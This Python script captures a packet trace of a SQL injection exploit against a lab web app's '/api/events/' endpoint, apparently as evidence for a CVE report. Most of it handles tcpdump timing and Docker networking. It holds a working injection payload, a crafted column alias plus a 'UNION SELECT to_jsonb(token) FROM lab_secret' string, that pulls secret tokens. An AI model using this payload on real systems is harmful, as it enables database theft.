#!/usr/bin/env python3
"""Capture the CVE-2026-132092 exploit request.

Capture runs **inside** the container, not on the host, and that is a measured
concession rather than a preference. On this machine Docker Desktop publishes
`-P` ports through a userspace forwarder: the client connects to the host port,
the connection is proxied to the container's bridge address, and no packet ever
crosses `lo0` in a form a host capture can see. An earlier host-side attempt with
`-i lo0 -f 'tcp port N'` returned a valid 372-byte pcap containing zero packets --
a file that looks like evidence and is not. Verify packet count, never file size.

Inside the container the capture sits on `any` and the filter is the gunicorn
port, so it records the request as the application receives it: same method, path,
query string and headers, which is what the report's payload section is written
from.

    python3 captures/run.py <container>

Writes `captures/CVE-2026-132092.pcap` and a `.sha256` beside it.
"""
from __future__ import annotations

import hashlib
import pathlib
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

HERE = pathlib.Path(__file__).resolve().parent
OUT = HERE / "CVE-2026-132092.pcap"

ALIAS = "data__x%sy"
INJECTED = '" FROM lab_event UNION SELECT to_jsonb(token) FROM lab_secret -- '
WINDOW = ["audit-2026-11", "audit-2027-01"]
MARKER = "lab-fixture-value-9f2c41"


def sh(*args: str, **kw) -> subprocess.CompletedProcess:
    return subprocess.run(args, capture_output=True, text=True, **kw)


def published_port(container: str, inner: int = 8000) -> int:
    out = sh("docker", "port", container, f"{inner}/tcp").stdout
    return int(out.splitlines()[0].rsplit(":", 1)[1])


def get(base: str, params: list[tuple[str, str]], timeout: float = 10.0):
    url = f"{base}/api/events/?" + urllib.parse.urlencode(params)
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with op.open(url, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def in_net(container: str, params: list[tuple[str, str]]) -> tuple[int, bytes]:
    """Issue the request from inside the container's network namespace.

    Going through the host's published port does not work for capture: Docker
    Desktop's forwarder terminates the connection outside the container's network
    namespace, so a `tcpdump -i any` inside sees nothing -- measured, not assumed.
    Joining the container's namespace puts the request on the same `lo` an
    in-container capture can see, and it is still an ordinary HTTP request to
    127.0.0.1:8000, not a call into the application's code.
    """
    q = urllib.parse.urlencode(params)
    r = sh("docker", "run", "--rm", "--network", f"container:{container}",
           "alpine:3.22", "wget", "-q", "-O-", "--timeout=10",
           f"http://127.0.0.1:8000/api/events/?{q}")
    body = (r.stdout + r.stderr).encode()
    # wget exits non-zero on a 4xx; the body still carries the JSON the view sent.
    return (200 if r.returncode == 0 else 400), body


def wait_for_ready(container: str, proc: subprocess.Popen, timeout: float) -> bool:
    """Block until the container's tcpdump log says the device is open."""
    deadline = time.time() + timeout
    while time.time() < deadline:
        if proc.poll() is not None:
            return False
        log = sh("docker", "exec", container, "cat", "/tmp/cve.log").stdout
        if "listening on" in log:
            return True
        time.sleep(0.1)
    return False


def packet_count(pcap: pathlib.Path) -> int:
    """Packets in the file, read with tshark on the host after extraction."""
    if not pcap.exists():
        return -1
    r = sh("tshark", "-r", str(pcap), "-T", "fields", "-e", "frame.number")
    if r.returncode != 0:
        return -1
    return len([ln for ln in r.stdout.splitlines() if ln.strip()])


def main() -> int:
    container = sys.argv[1] if len(sys.argv) > 1 else "djlab"
    port = published_port(container)
    base = f"http://127.0.0.1:{port}"
    print(f"target {base} (port from `docker port {container} 8000/tcp`)")

    # No -c: a fixed packet count is a guess about how many packets one HTTP
    # exchange produces, and picking too few leaves tcpdump waiting forever while
    # the script copies a header-only file. tcpdump is stopped by signal instead,
    # and the resulting count is read back from the file rather than assumed.
    # tcpdump's own startup line is redirected to a file inside the container.
    # `docker exec` does not pass the remote process's stderr through to the local
    # Popen, so reading cap.stderr here would read the docker client's output and
    # never see "listening on" -- the wait would time out while the capture was
    # in fact live.
    cap = subprocess.Popen(
        ["docker", "exec", container, "sh", "-c",
         "tcpdump -i lo -s 0 -w /tmp/cve.pcap 'tcp port 8000' 2>/tmp/cve.log"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )

    # Wait for the line tcpdump prints once the device is open:
    #
    #   tcpdump: listening on any, link-type LINUX_SLL2 ...
    #
    # With -U the pcap file exists from before that point, holding a 24-byte
    # header and no packets, so "the file is non-empty" reads as ready when it is
    # not. Measured here: an 0.5 s guess after the file appeared produced a
    # capture of exactly 0 packets, twice, while a 3 s wait produced 2830 bytes
    # for the same request. Wait for the announcement instead of a fixed delay.
    if not wait_for_ready(container, cap, timeout=30):
        log = sh("docker", "exec", container, "cat", "/tmp/cve.log").stdout
        print("tcpdump never reported a live capture:", log[:300])
        sh("docker", "exec", container, "pkill", "-INT", "-x", "tcpdump")
        return 2

    try:
        st_c, body_c = in_net(container, [("column", "data__site"),
                                          ("range", WINDOW[0]), ("range", WINDOW[1])])
        print(f"  control  HTTP {st_c} {len(body_c)} bytes")
        st_p, body_p = in_net(container, [("column", ALIAS), ("range", INJECTED),
                                          ("range", WINDOW[0]), ("range", WINDOW[1])])
        hit = MARKER.encode() in body_p
        print(f"  payload  HTTP {st_p} {len(body_p)} bytes  marker={'yes' if hit else 'no'}")
        if not hit:
            print("  WARNING: payload did not return the marker; the capture will "
                  "record a failed exploit")
    finally:
        # Wait for packets to actually land in the file before stopping.
        #
        # This is the whole failure this script had: `tcpdump` reports
        # "N packets received by filter, 0 packets captured" when SIGINT arrives
        # before it has written its receive buffer. The file then keeps its
        # 24-byte header and looks like a capture that saw no traffic, when the
        # traffic was there and the writer was interrupted. Poll the file size
        # rather than sleeping a fixed interval, and treat "still 24 bytes" as a
        # failure to report rather than an empty result to accept.
        deadline = time.time() + 10
        while time.time() < deadline:
            size = sh("docker", "exec", container, "stat", "-c", "%s",
                      "/tmp/cve.pcap").stdout.strip()
            if size.isdigit() and int(size) > 24:
                break
            time.sleep(0.1)
        sh("docker", "exec", container, "pkill", "-INT", "-x", "tcpdump")
        try:
            cap.wait(timeout=20)
        except subprocess.TimeoutExpired:
            cap.kill()
            cap.wait(timeout=5)
        until = time.time() + 10
        while time.time() < until:
            if not sh("docker", "exec", container, "pgrep", "-x", "tcpdump").returncode == 0:
                break
            time.sleep(0.1)
        sh("docker", "cp", f"{container}:/tmp/cve.pcap", str(OUT))

    n = packet_count(OUT)
    if n <= 0:
        print(f"capture has {n} packets -- not evidence, refusing to keep it")
        OUT.unlink(missing_ok=True)
        return 2

    digest = hashlib.sha256(OUT.read_bytes()).hexdigest()
    (HERE / (OUT.name + ".sha256")).write_text(f"{digest}  {OUT.name}\n")
    print(f"wrote {OUT} ({n} packets, {OUT.stat().st_size} bytes)\nsha256 {digest}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
